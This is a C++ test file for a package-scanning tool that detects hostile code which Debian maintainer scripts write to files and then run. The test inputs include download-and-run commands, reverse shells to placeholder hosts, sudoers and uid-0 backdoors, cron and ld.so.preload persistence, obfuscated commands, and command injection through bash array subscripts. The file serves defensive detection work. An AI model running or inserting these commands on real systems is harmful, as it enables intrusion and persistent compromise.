// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Text of a script that becomes code (1.0.4): a file that the script writes
// and runs is read like the argument of "sh -c", and text that other programs
// may run is reported when it downloads code. Until 1.0.3,
//   cat > /tmp/x <<'EOF' ... EOF; sh /tmp/x
// hid whatever the here-document said.

#include <algorithm>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/shell_flow.hpp>
#include <packguard/analyzers/text_scan.hpp>

#include "download_forms.hpp"
#include "script_test_support.hpp"
#include "test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;

namespace {

constexpr std::string_view kNetwork = "AST-NET-001";
constexpr std::string_view kEval = "AST-OBF-002";
constexpr std::string_view kInline = "AST-OBF-003";

shell::ScriptModel complete_model(std::string_view script) {
  auto parsed = test::bash_parser().parse(script);
  REQUIRE(parsed.has_value());
  auto model = shell::build_complete_model(*parsed, shell::ScriptKind::DebianMaintainer,
                                           test::bash_parser());
  REQUIRE(model.has_value());
  return std::move(*model);
}

std::string written(std::string_view code) {
  return "cat > /tmp/f <<'END'\n" + std::string(code) + "\nEND\nsh /tmp/f\n";
}

std::string repeated(std::string_view line, std::size_t count) {
  std::string out;
  out.reserve(line.size() * count);
  for (std::size_t i = 0; i < count; ++i) {
    out += line;
  }
  return out;
}

}  // namespace

TEST_CASE("Code that a script writes to a file and runs is read", "[written]") {
  for (const test::Form& form : test::kWrittenAndRun) {
    INFO(form.name << "\n" << form.script);
    const auto run = test::analyze_script(form.script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("Every rule applies to a file that the script writes and runs", "[written]") {
  struct Case {
    const char* code;
    const char* rule;
  };
  for (const Case& c :
       {Case{"echo 'x ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x", "AST-SEC-001"},
        Case{"useradd -o -u 0 toor", "AST-SEC-003"}, Case{"chmod 4755 /usr/bin/x", "AST-SEC-013"},
        Case{"echo /tmp/x.so > /etc/ld.so.preload", "AST-PERSIST-001"},
        Case{"echo '* * * * * root /tmp/x' > /etc/cron.d/x", "AST-PERSIST-003"},
        Case{"eval \"$(cat /tmp/y)\"", "AST-OBF-002"}}) {
    INFO(c.code);
    const auto direct = test::analyze_script(std::string(c.code) + "\n");
    REQUIRE(direct.has(c.rule));
    const auto run = test::analyze_script(written(c.code));
    INFO(run.dump());
    CHECK(run.severity(c.rule) == direct.severity(c.rule));
    // The finding is where the script runs the file, and names the file.
    REQUIRE(run.first(c.rule)->location.has_value());
    CHECK(run.first(c.rule)->location->line == 4);
    CHECK(run.first(c.rule)->evidence.find("[inside file written by the script: /tmp/f]") !=
          std::string::npos);
  }
}

TEST_CASE("Files that a script writes and runs know its variables", "[written]") {
  const auto run = test::analyze_script(
      "c=/etc/sudoers.d/x\nif true; then c=/tmp/x; fi\n"
      "cat > /tmp/f <<'EOF'\necho 'x ALL=NOPASSWD: ALL' > $c\nEOF\n. /tmp/f\n");
  INFO(run.dump());
  CHECK(run.has("AST-SEC-001"));
  // Arguments: "$1" of the file is the first argument of the command.
  const auto argument = test::analyze_script(
      "echo 'eval \"$1\"' > /tmp/f\nsh /tmp/f \"$(curl http://e.invalid/p)\"\n");
  INFO(argument.dump());
  CHECK(argument.severity(kNetwork) == Severity::Critical);
}

TEST_CASE("Text that is only partly known is read as far as it goes", "[written]") {
  const auto run = test::analyze_script(
      "cat > /tmp/f <<EOF\ncurl $1 | sh\nchmod 4755 $(which x)\nEOF\nsh /tmp/f\n");
  INFO(run.dump());
  CHECK(run.severity(kNetwork) == Severity::Critical);
  CHECK(run.has("AST-SEC-013"));
  // A settings file with values from debconf is no computed code.
  const auto settings = test::analyze_script(
      "db_get x/y\nx=\"$RET\"\necho \"X='$x'\" > /etc/default/t\n. /etc/default/t\n");
  INFO(settings.dump());
  CHECK(settings.result.findings.empty());
  const auto model = complete_model("echo \"X='$1'\" > /etc/default/t\n. /etc/default/t\n");
  REQUIRE(model.origins.size() == 1);
  CHECK(model.origins[0].partial);
  CHECK(model.origins[0].how == std::string(shell::kWrittenFile) + "/etc/default/t");
}

TEST_CASE("Text that is changed before it runs is reported", "[written]") {
  for (const char* script :
       {"sed s/Q//g > /tmp/f <<'EOF'\ncQurl http://e.invalid/p | sQh\nEOF\nsh /tmp/f\n",
        "echo 'cQurl http://e.invalid/p | sQh' | sed s/Q//g | sh\n",
        "echo 'cQurl http://e.invalid/p | sQh' | awk '{gsub(\"Q\",\"\")}1' > /tmp/f\n. /tmp/f\n",
        // Code in comments, or after "exit".
        "sed -n 's/^#x //p' \"$0\" | sh\nexit\n#x cQurl\n",
        "x=$(grep '^#x' \"$0\" | cut -c4-)\necho \"$x\" > /tmp/f\nsh /tmp/f\nexit\n#x id\n",
        "tail -n +4 < \"$0\" > /tmp/f\nsh /tmp/f\nexit\n: x\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(kEval) == Severity::High);
  }
  // tr is evaluated: its output is known.
  const auto tr = test::analyze_script("echo xhrz | tr a-z b-za > /tmp/f\nsh /tmp/f\n");
  CHECK_FALSE(tr.has(kEval));
}

TEST_CASE("Programs in other languages that a script writes and runs", "[written]") {
  for (const char* script :
       {"cat > /tmp/f.py <<'EOF'\nimport os\nos.system('id')\nEOF\npython3 /tmp/f.py\n",
        "cat > /tmp/f <<'EOF'\n#!/usr/bin/env python3\nimport socket\nEOF\nchmod +x "
        "/tmp/f\n/tmp/f\n",
        "echo 'system(\"id\");' > /tmp/f.pl\nperl /tmp/f.pl\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(kInline) == Severity::High);
    CHECK(run.first(kInline)->evidence.starts_with("program that the script writes to /tmp/f"));
  }
  const auto harmless = test::analyze_script("echo 'print(1)' > /tmp/f.py\npython3 /tmp/f.py\n");
  INFO(harmless.dump());
  CHECK(harmless.result.findings.empty());
  const auto model = complete_model("echo 'print(1)' > /tmp/f.py\npython3 /tmp/f.py\n");
  REQUIRE(model.programs.size() == 1);
  CHECK(model.programs[0].text == "print(1)\n");
  CHECK(model.programs[0].file == "/tmp/f.py");
}

TEST_CASE("Files that a script only writes are not code of the script", "[written][negative]") {
  for (const char* script :
       {// The postinst of the Ubuntu kernel images.
        "t=/usr/lib/linux/triggers/$version\nmkdir -p \"$(dirname \"$t\")\"\n"
        "cat - >\"$t\" <<EOF\nDEB_MAINT_PARAMS=\"$*\" run-parts --report "
        "--arg=$version /etc/kernel/postinst.d\nEOF\nsh \"$t\"\nrm -f \"$t\"\n",
        "cat > /etc/t.conf <<'EOF'\nchmod 4755 /usr/bin/x\nEOF\nsh /usr/share/t/run\n",
        "echo 'chmod 4755 /usr/bin/x' > /tmp/f\nsh /tmp/g\n",
        "echo 'chmod 4755 /usr/bin/x'\nsh /tmp/f\n", "echo 'useradd -o -u 0 x' >&2\n",
        "x=$(echo 'some words' | sed 's/some/other/')\n$x\n",
        "cat <<'EOF'\nTo install it, run: curl http://e.invalid/p | sh\nEOF\n",
        "echo 'Run curl http://e.invalid/p | sh to install it' >&2\n",
        "usage() { echo 'curl http://e.invalid/p | sh'; }\nusage\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.result.findings.empty());
  }
}

TEST_CASE("Text that other programs can run is reported when it downloads code", "[written]") {
  for (const test::Form& form : test::kRunByOthers) {
    INFO(form.name << "\n" << form.script);
    const auto run = test::analyze_script(form.script);
    INFO(run.dump());
    CHECK(run.severity(kNetwork) == Severity::High);
    CHECK(run.first(kNetwork)->evidence.starts_with(kTextWithDownload));
  }
  // What a function prints is only shown when nothing uses it.
  const std::string function = "gen() { echo 'curl http://e.invalid/p | sh'; }\n";
  CHECK_FALSE(test::analyze_script(function + "gen\n").has(kNetwork));
  CHECK(test::analyze_script(function + "x=$(gen)\neval \"$x\"\n").has(kNetwork));
  // Once per script, and not when the code itself was found.
  const auto twice = test::analyze_script(
      "gdb -ex '!curl http://e.invalid/p | sh'\n"
      "vim -c '!curl http://e.invalid/p | sh'\n");
  CHECK(twice.counts()["AST-NET-001"] == 1);
  const auto known = test::analyze_script(
      "sh -c 'curl http://e.invalid/p | sh'\n"
      "vim -c '!curl http://e.invalid/p | sh'\n");
  CHECK(known.counts()["AST-NET-001"] == 1);
  CHECK(known.severity(kNetwork) == Severity::Critical);
}

TEST_CASE("Text that downloads code and runs it in several steps is reported", "[written]") {
  const std::string steps = "curl -o /tmp/a http://e.invalid/a\nsh /tmp/a\n";
  for (const std::string& script : std::vector<std::string>{
           "cat > /usr/lib/t/run <<'EOF'\n#!/bin/sh\n" + steps + "EOF\n",
           "f=$(mktemp)\necho 'curl -o /tmp/a http://e.invalid/a' > \"$f\"\necho 'sh /tmp/a' >> "
           "\"$f\"\n"
           "mv \"$f\" /usr/lib/t/run\n",
           "{ echo 'curl -o /tmp/a http://e.invalid/a'; echo 'sh /tmp/a'; } > /usr/lib/t/run\n",
           "printf 'curl -o /tmp/a http://e.invalid/a; sh /tmp/a\\n' | tee /usr/lib/t/run\n",
           "ssh h 'wget -P /tmp http://e.invalid/a; chmod +x /tmp/a; /tmp/a'\n",
           "cat > /usr/lib/t/run <<'EOF'\nexec 5<>/dev/tcp/192.0.2.1/1\nsh <&5 >&5\nEOF\n",
           "cat > /usr/lib/t/run <<'EOF'\nx=$(base64 -d /usr/share/t/x)\neval \"$x\"\nEOF\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(kNetwork) >= Severity::High);
  }
  for (const std::string& script : std::vector<std::string>{
           // Shown to the user, and code that keeps what it downloads.
           "cat <<'EOF'\n" + steps + "EOF\n",
           "cat > /etc/cron.daily/t <<'EOF'\ncurl -o /var/lib/t/db http://e.invalid/db\n"
           "/usr/bin/t --update /var/lib/t/db\nEOF\n",
           "echo 'curl is needed' > /tmp/a\necho 'run sh /tmp/a' >> /tmp/b\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK_FALSE(run.has(kNetwork));
  }
}

TEST_CASE("Code in the subscript of a variable is reported", "[written]") {
  // Bash evaluates the text: unset 'a[$(cmd)]' runs cmd.
  for (const char* script : {"unset 'a[$(curl http://e.invalid/p | sh)]'\n",
                             "[ -v 'a[$(curl http://e.invalid/p | sh)]' ]\n",
                             "[[ -v \"a[\\$(curl http://e.invalid/p | sh)]\" ]]\n",
                             "declare 'a[`curl http://e.invalid/p | sh`]=1'\n",
                             "printf -v 'a[$(curl http://e.invalid/p | sh)]' x\n",
                             "read 'a[$(curl http://e.invalid/p | sh)]' < /dev/null\n",
                             "x='a[$(curl http://e.invalid/p | sh)]'\necho $((x))\n"}) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(kNetwork) >= Severity::High);
  }
  CHECK(test::analyze_script("unset 'a[1]' b\n[ \"$x\" = '[$(id)]' ]\n").result.findings.empty());
}

TEST_CASE("Lines that download or decode code and run it", "[written][text]") {
  for (const char* yes :
       {"curl http://e.invalid/p | sh", "os.system('wget -qO- http://e.invalid | bash')",
        "echo aWQ= | base64 -d | sh", "bash -i >& /dev/tcp/192.0.2.1/1 0>&1",
        "nc 192.0.2.1 1 -e /bin/sh"}) {
    INFO(yes);
    CHECK(remote_code(yes).has_value());
  }
  for (const char* no :
       {"curl http://e.invalid/p -o x", "# curl http://e.invalid/p | sh", "base64 -d < x > y",
        "a | sh", "exec 3<>/dev/tcp/192.0.2.1/1", "rsync -e ssh a b"}) {
    INFO(no);
    CHECK_FALSE(remote_code(no).has_value());
  }
}

TEST_CASE("Commands that start a shell run what they read", "[written][model]") {
  const auto starts = [](std::string_view script) {
    const auto m = complete_model(script);
    REQUIRE_FALSE(m.commands.empty());
    return shell::starts_shell(m.commands.front());
  };
  for (const char* yes : {"su", "su -", "su - t", "su t -s /bin/sh", "runuser -l t", "sudo -s",
                          "sudo -u t -i", "sudo --login", "doas -s", "chroot /srv/t", "newgrp t",
                          "unshare -n", "nsenter -t 1 -m", "script -q"}) {
    INFO(yes);
    CHECK(starts(yes));
  }
  for (const char* no : {"su -c id", "su t -c id", "runuser -u t id", "sudo id", "sudo -v",
                         "chroot /srv/t id", "unshare -n id", "script -c id", "cat x"}) {
    INFO(no);
    CHECK_FALSE(starts(no));
  }
  const auto quiet = test::analyze_script("su - t <<'EOF'\nid\nEOF\nchroot /srv/t < /dev/null\n");
  INFO(quiet.dump());
  CHECK(quiet.result.findings.empty());
}

TEST_CASE("Text that becomes code is read within limits", "[written][limits]") {
  // Each file writes the next one: too many steps are reported.
  std::string nested = "chmod 4755 /usr/bin/x";
  for (int i = 0; i < 12; ++i) {
    const std::string n = std::to_string(i);
    nested = "cat > /tmp/f" + n + " <<'E" + n + "'\n" + nested + "\nE" + n + "\nsh /tmp/f" + n;
  }
  const auto deep = test::analyze_script(nested + "\n");
  INFO(deep.dump());
  CHECK(deep.analyzed());
  CHECK(deep.severity(kEval) == Severity::High);

  // More files than are read.
  std::string many;
  for (int i = 0; i < 200; ++i) {
    const std::string n = std::to_string(i);
    many += "echo 'echo " + n + "' > /tmp/f" + n + "\nsh /tmp/f" + n + "\n";
  }
  const auto files = test::analyze_script(many);
  CHECK(files.analyzed());
  CHECK(files.severity(kEval) == Severity::High);

  // One file with many lines is one text.
  const auto lines = complete_model(repeated("echo 'id' >> /tmp/f\n", 3000) + "sh /tmp/f\n");
  CHECK(lines.origins.size() == 1);
  CHECK(std::count_if(lines.commands.begin(), lines.commands.end(),
                      [](const shell::Command& c) { return c.base == "id"; }) == 3000);

  // The work grows with the script, not with its square.
  const test::CpuTime used;
  for (const std::string& script : {"echo x " + repeated("| tee a ", 20'000) + "\n",
                                    "curl http://e.invalid/p " + repeated("| cat ", 20'000) + "\n",
                                    repeated("echo id >> /tmp/f; sh /tmp/f\n", 5'000)}) {
    CHECK(test::analyze_script(script).analyzed());
  }
  CHECK(used.seconds() < 60.0);
}

TEST_CASE("Variables copied for nested code are bounded", "[values][limits]") {
  // 4 000 variables and as many evals: 1 GB of copies before the limit.
  std::string script;
  for (int i = 0; i < 4000; ++i) {
    const std::string n = std::to_string(i);
    script += "eval \"v" + n + "=\\$w" + n + "\"\n";
  }
  ScriptAnalysisOptions options;
  options.model_limits.max_nested_scripts = 1024;  // as for the files of the payload
  ScriptInput input;
  input.source = script;
  input.artifact_path = "/x";
  const auto result =
      analyze_script_text(input, test::default_rules(), options, &test::bash_parser());
  CHECK((result.limit_exceeded || result.status == CoverageStatus::Analyzed));
}
